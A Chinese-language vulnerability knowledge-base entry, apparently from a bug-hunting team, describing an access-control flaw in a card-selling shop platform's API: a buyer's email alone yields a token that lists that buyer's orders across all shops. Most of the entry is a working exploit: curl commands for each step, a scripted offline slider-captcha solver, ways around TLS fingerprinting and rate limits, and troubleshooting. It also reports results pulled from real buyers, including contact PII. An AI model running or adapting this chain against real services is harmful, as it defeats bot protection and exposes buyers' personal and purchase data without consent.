# 16688 系发卡商城 shopApi email 分支：仅凭买家邮箱枚举其全平台跨店铺全部订单

## 一句话结论

`POST /shopApi/order/generateToken` 的 `keywords` 有两种查询类型：

- `keywords=<trade_no>` → `queryType=order`，token 只对那一单有效（单订单读链见 kb#28096）；
- `keywords=<contact_email>` → `queryType=email`，签发的是 **email 作用域** token；随后 `POST /shopApi/order/query` 空 body 一次返回该邮箱名下**全部店铺、全部订单**（实测 50 条 / 跨 6 家店），且分页参数无效（恒全量）。

缺陷点：`generateToken` 的 email 分支**不校验请求者与该邮箱的归属关系**——零账号、零 Cookie、零支付，只要知道买家邮箱（可从任一条已泄露订单 detail 的 `contact_email` 取得）即可批量拉全量订单列表。

## 前置条件

- 目标：`https://<16688-host>`（秋风发卡/鲸商城同源发卡商城，路由前缀 `/shopApi/`）。
- **零 Cookie、零账号、零支付**。
- 一个真实买家的 `contact_email`。
- 通道：该域 curl 直连常 TLS EOF；优先 Python `ssl` 裸 socket（**不设 ALPN**）经 CONNECT 代理，或 `curl -sk --noproxy '*'` 直连源站。
- 串行间隔 ≥2.6s（更密会出 520/429）。
- 滑块可纯脚本离线求解（无需打码平台）；`captchaPass` **单次消费**，每邮箱每次签发需重新解一次。
- `trade_no` 必须单发（传数组回 500）。

## 复现步骤

### 0) 通道自检（可选）

```bash
curl -sS -k --noproxy '*' -X POST "https://<16688-host>/adminApi/auth/cryptoConfig" \
  -H 'Content-Type: application/json;charset=UTF-8' -d '{}'
# 期望 200/616B {"code":1,"msg":"success","data":{"enabled":1,...}}
```

### 1) 取滑块素材并离线求解

```bash
curl -sS -k --noproxy '*' -X POST "https://<16688-host>/shopApi/captcha/create" \
  -H 'Content-Type: application/json;charset=UTF-8' -d '{"scene":"shop_order_query"}'
```

返回 `challengeId / boardWidth=300 / boardHeight=150 / pieceSize=52 / pieceTop=49`，以及 `background`、`piece` 两段完整 PNG base64。

离线求解：解码两张 PNG 后，用

- 灰度梯度归一化互相关（corr）
- 梯度幅值 Jaccard（jac）

两法交叉取同一点（实测多轮 corr 0.80~0.84 / jac 0.60~0.70 一致命中）。按 27 点 ease-out 合成轨迹，**末点 x 必须等于提交的 slideX**，并在**同一条 TLS keep-alive 连接**上提交：

```bash
curl -sS -k --noproxy '*' -X POST "https://<16688-host>/shopApi/captcha/check" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -d '{"challengeId":"<id>","slideX":<x>,"track":[...],"scene":"shop_order_query"}'
# 期望 200/107B {"code":1,"msg":"验证通过","data":{"captchaPass":"<32字符>"}}
```

### 2) email 分支签发 token（核心判据）

```bash
curl -sS -k --noproxy '*' -c ck.txt -D - \
  -X POST "https://<16688-host>/shopApi/order/generateToken" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -d '{"keywords":"<buyer@example.com>","captchaPass":"<32字符>"}'
```

命中形态：

- `HTTP 200 / 73B`
- body：`{"code":1,"msg":"success","data":{"queryType":"email"}}`
- 响应头：`Set-Cookie: shop-order-token=<48字符>; Max-Age=1800; HttpOnly; Secure; SameSite=None`

> 若 `keywords` 传 trade_no，则 `data.queryType=order` 且带 `trade_no` 字段——这是另一条分支，不要混用。

### 3) 一次拉全量订单列表

```bash
curl -sS -k --noproxy '*' -b ck.txt \
  -X POST "https://<16688-host>/shopApi/order/query" \
  -H 'Content-Type: application/json;charset=UTF-8' -d '{}'
```

判据：

- `HTTP 200 / 31286B`（50 条规模）`{"code":1,"data":{"type":"list","list":[...]}}`
- 每条 list item 仅 8 键：`trade_no / store{shop_no,shop_alias,name,contact_qq,contact_wechat} / goods_name / goods_image / status / total_amount / refund_amount / create_time`
- 一个邮箱一次签发即返回该邮箱**全平台**订单：实测 50 条跨 6 家店铺（33/12/2/1/1/1），时间跨度 2026-10-24 ~ 11-12
- 三档横向验证：同一接口不同邮箱分别返回 `n=1（629B）/ n=2（1374B）/ n=50（31286B）` → 按 email 聚合、无上限
- **分页无效**：`{"page":2,"limit":100}` 与 `{"page":1,"limit":100}` 均返回同一 50 条（首尾 `trade_no` 完全一致，仅 `time` 字段差异）→ 无翻页障碍、一次拖全

### 4) 逐笔读取完整订单对象

```bash
curl -sS -k --noproxy '*' -b ck.txt \
  -X POST "https://<16688-host>/shopApi/order/detail" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -d '{"trade_no":"<trade_no>","visitor_key":"<uuid4>"}'
# 期望 200/8365B，data 为 37 键完整对象
```

关键字段：`contact_email / contact_qq / contact_wechat / shop_no / shop_alias / store_name / goods_no / goods_name / quantity / unit_price / total_amount / fee / status / paid_time / delivered_time / create_time / delivery_method / delivery_hidden / cards / content / instruction`。

## token 作用域三态（必须做，否则会误判）

| 读取对象 | 响应 | 含义 |
|---|---|---|
| 签发 token 的那个 email 名下任一单 | 200 / 8365B | token 为无状态 bearer，作用域=该 email |
| 另一买家的真实单号 | 200 / 82B `{"code":0,"msg":"查询已失效，请重新验证"}` | detail 层不跨买家 |
| 不存在的单号 | 200 / 64B `{"code":0,"msg":"订单不存在"}` | 订单不存在 |

⇒ 访问控制缺陷发生在 `generateToken` 的 **email 分支 + query 列表层**；`detail` 层仍严格按 email 绑定。

## 影响与边界（不超卖）

- 泄露面：任意买家邮箱名下全平台订单元数据 + 店铺客服信息 + 下单/支付/交付时间 + 实付金额；配合 detail 可逐笔取 `contact_email/contact_qq/contact_wechat` 等 PII。
- **不含兑换凭证**：`status∈{4,5}` 的已发货/已完成订单 `delivery_hidden=1` 时 `cards/content/instruction` 均为空；`unlockDelivery` 仍要求真实支付流水号或买家邮箱验证码，自造值被业务层拒绝。
- list item 不含 `contact_email`；`store.contact_qq/contact_wechat` 是店铺客服，不是买家 PII，别混算。

## 失败时的常见原因

1. **curl TLS unexpected eof / 0 字节**：该域对 curl TLS 指纹不友好，改用 Python `ssl` 裸 socket（不设 ALPN），或 `--noproxy '*'` 直连源站。
2. **走平台 mitm 代理**：响应被改写/流量不入库 → 全阴性。优先直连。
3. **`captchaPass` 重复使用**：第二次必回 `79B「请先完成滑块安全验证」`，每邮箱每次签发重新解一次。
4. **滑块 x 偏 1~2px**：直接失败；两法必须交叉同点，轨迹末点 x == slideX。
5. **`generateToken` 用的还是 trade_no**：返回 `queryType=order`，后续 query 列表拿不到全量；email 分支必须传邮箱字面量。
6. **`/shopApi/order/query` 传了 `status`**：会按状态过滤，拿不到全量；空 body 不传 `status`。
7. **`trade_no` 传数组**：HTTP 500 / 56B，批量形态被拒，只能单发。
8. **把 82B「查询已失效」当成封号**：那是 token 作用域外订单，不是接口挂了。

## 与既有条目的区别

- kb#28096（同产品同 shopApi）记录的是 `keywords=trade_no` 的**单订单读链**：`order/status` 枚举单号 → 滑块 → `generateToken` → `detail`；
- 本条是 `keywords=email` 的**批量分支**：无需知道任何 trade_no，一个邮箱直接换全平台订单列表，且分页无效。此前用随机邮箱/自建单测得 `n=1` 属样本偏差，真实买家邮箱可返回 50 条。